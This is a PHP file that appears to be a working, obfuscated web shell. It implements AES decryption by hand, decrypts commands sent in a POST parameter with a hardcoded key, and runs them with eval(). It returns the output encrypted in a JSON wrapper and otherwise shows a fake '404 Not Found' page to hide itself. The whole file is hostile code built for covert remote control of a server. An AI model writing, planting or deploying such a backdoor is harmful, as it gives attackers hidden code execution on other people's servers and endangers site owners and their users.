<?php
/* 54a8004f0e35 */
/* 6406830b202c */
function uo22ji5c3($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$o624='e45e329feb5d925b';
function yr7meq($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function u1ata11k($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function iy1bq5vr6(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=yr7meq($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^u1ata11k($s,1)^u1ata11k($s,2)^u1ata11k($s,3)^u1ata11k($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function aby503gp($key){$tr=iy1bq5vr6();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$ip87310=$w[$i-1];if($i%4==0){$ip87310=array($ip87310[1],$ip87310[2],$ip87310[3],$ip87310[0]);for($j=0;$j<4;$j++){$ip87310[$j]=$sb[$ip87310[$j]];}$ip87310[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$ip87310[0],$w[$i-4][1]^$ip87310[1],$w[$i-4][2]^$ip87310[2],$w[$i-4][3]^$ip87310[3]);}return $w;}
function hpif944q5(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function djuaw2(&$st){for($r=1;$r<4;$r++){$ip87310=array();for($c=0;$c<4;$c++){$ip87310[($c+$r)%4]=$st[$r][$c];}$st[$r]=$ip87310;}}
function owlnk8lo(&$st){$tr=iy1bq5vr6();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function gd6k8o(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=yr7meq($a0,14)^yr7meq($a1,11)^yr7meq($a2,13)^yr7meq($a3,9);$st[1][$c]=yr7meq($a0,9)^yr7meq($a1,14)^yr7meq($a2,11)^yr7meq($a3,13);$st[2][$c]=yr7meq($a0,13)^yr7meq($a1,9)^yr7meq($a2,14)^yr7meq($a3,11);$st[3][$c]=yr7meq($a0,11)^yr7meq($a1,13)^yr7meq($a2,9)^yr7meq($a3,14);}}
function knwpt($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}hpif944q5($st,$w,10);for($rd=9;$rd>=1;$rd--){djuaw2($st);owlnk8lo($st);hpif944q5($st,$w,$rd);gd6k8o($st);}djuaw2($st);owlnk8lo($st);hpif944q5($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function zbfsjtiv2($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function brx9i($data,$key){$w=aby503gp($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=knwpt($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function ja1jojqg($data){$hggzem3='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$hggzem3[($b>>4)&15].$hggzem3[$b&15];}return $out;}
function pod3xfvi($data,$key){$w=aby503gp($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=knwpt($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$gmh0=$_POST['d'];
$jaw4p=brx9i(zbfsjtiv2($gmh0),$o624);
$bhf6=explode('|',$jaw4p,2);
$prxsp=$bhf6[0];
$nxksr7p=$bhf6[1];
if(isset($bhf6[1])&&$bhf6[1]!==''){
	ob_start();
	eval($nxksr7p);
	$plaw=ob_get_clean();
	$hggzem3=ja1jojqg($plaw);
	$ip87310=uo22ji5c3(8).pack('N',strlen($hggzem3)).$hggzem3;
	$ip87310=$ip87310.uo22ji5c3(16-(strlen($ip87310)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.ja1jojqg(pod3xfvi($ip87310,$o624)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
